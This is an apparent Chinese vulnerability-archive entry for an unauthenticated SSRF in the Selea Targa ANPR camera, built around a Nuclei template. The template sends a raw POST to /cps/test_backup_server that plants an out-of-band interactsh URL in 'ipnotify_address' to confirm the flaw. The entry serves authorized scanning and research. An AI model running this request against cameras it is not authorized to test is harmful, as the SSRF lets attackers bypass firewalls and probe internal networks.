---
title: 'targa-camera-ssrf: Selea Targa IP OCR-ANPR Camera - Unauthenticated SSRF'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Selea Targa IP OCR-ANPR Camera
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/targa-camera-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/xysGj0N_HHaFsSKIAaS8qrERIbkuWF9MgTYck55LAIfgNC6I14F_ryoYAePKXYCmOMN5AwS8lpvhezc7m5qvFPBY5ZNgjY_0xsN9VvX4Z1iLfaZuJiHhO4Op3g
references:
- https://www.exploit-db.com/exploits/49457
- https://www.vulncheck.com/advisories/selea-targa-ip-camera-ssrf
- https://s4e.io/tools/selea-targa-ip-ocr-anpr-camera-detection-scanner
- https://www.vulncheck.com/advisories/selea-targa-ip-camera-path-traversal
- https://github.com/projectdiscovery/nuclei-templates/issues/7401
- https://nvd.nist.gov/vuln/detail/CVE-2021-47728
---

# targa-camera-ssrf: Selea Targa IP OCR-ANPR Camera - Unauthenticated SSRF

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xysGj0N_HHaFsSKIAaS8qrERIbkuWF9MgTYck55LAIfgNC6I14F_ryoYAePKXYCmOMN5AwS8lpvhezc7m5qvFPBY5ZNgjY_0xsN9VvX4Z1iLfaZuJiHhO4Op3g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Selea Targa IP OCR-ANPR Camera
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Unauthenticated Server-Side Request Forgery (SSRF) vulnerability exists in the Selea ANPR camera within several functionalities. The application parses user supplied data in the POST JSON parameters 'ipnotify_address' and 'url' to construct an image request or check DNS for IP notification. Since no validation is carried out on the parameters, an attacker can specify an external domain and force the application to make an HTTP request to an arbitrary destination host. This can be used by an external attacker for example to bypass firewalls and initiate a service and network enumeration on the internal network through the affected application.

## PoC

```yaml
id: targa-camera-ssrf

info:
  name: Selea Targa IP OCR-ANPR Camera - Unauthenticated SSRF
  author: gy741
  severity: high
  description: Unauthenticated Server-Side Request Forgery (SSRF) vulnerability exists in the Selea ANPR camera within several functionalities. The application parses user supplied data in the POST JSON parameters 'ipnotify_address' and 'url' to construct an image request or check DNS for IP notification. Since no validation is carried out on the parameters, an attacker can specify an external domain and force the application to make an HTTP request to an arbitrary destination host. This can be used by an external attacker for example to bypass firewalls and initiate a service and network enumeration on the internal network through the affected application.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2021-5617.php
  metadata:
    max-request: 1
  tags: targa,ssrf,oast,iot,camera,selea,vuln

http:
  - raw:
      - |
        POST /cps/test_backup_server?ACTION=TEST_IP&NOCONTINUE=TRUE HTTP/1.1
        Host: {{Hostname}}
        content-type: application/json
        Accept: */*

        {"test_type":"ip","test_debug":false,"ipnotify_type":"http/get","ipnotify_address":"http://{{interactsh-url}}","ipnotify_username":"","ipnotify_password":"","ipnotify_port":"0","ipnotify_content_type":"","ipnotify_template":""}

    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "http"
# digest: 490a00463044022031f68c1d40ba4380677369556ef4c517c77aa93e465c4efbfea77ceac8190a7002202909763e13761d5753dcaafca719d71e7b935bd7e7a65d987e1e3b0c8f11c4fe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_targa-camera-ssrf-selea-targa-ip-ocr-anpr-camera-unauthenticated-ssrf.yaml`](../../pocs/2025/2025_targa-camera-ssrf-selea-targa-ip-ocr-anpr-camera-unauthenticated-ssrf.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/targa-camera-ssrf.yaml
- https://www.exploit-db.com/exploits/49457
- https://www.vulncheck.com/advisories/selea-targa-ip-camera-ssrf
- https://s4e.io/tools/selea-targa-ip-ocr-anpr-camera-detection-scanner
- https://www.vulncheck.com/advisories/selea-targa-ip-camera-path-traversal
- https://github.com/projectdiscovery/nuclei-templates/issues/7401
- https://nvd.nist.gov/vuln/detail/CVE-2021-47728
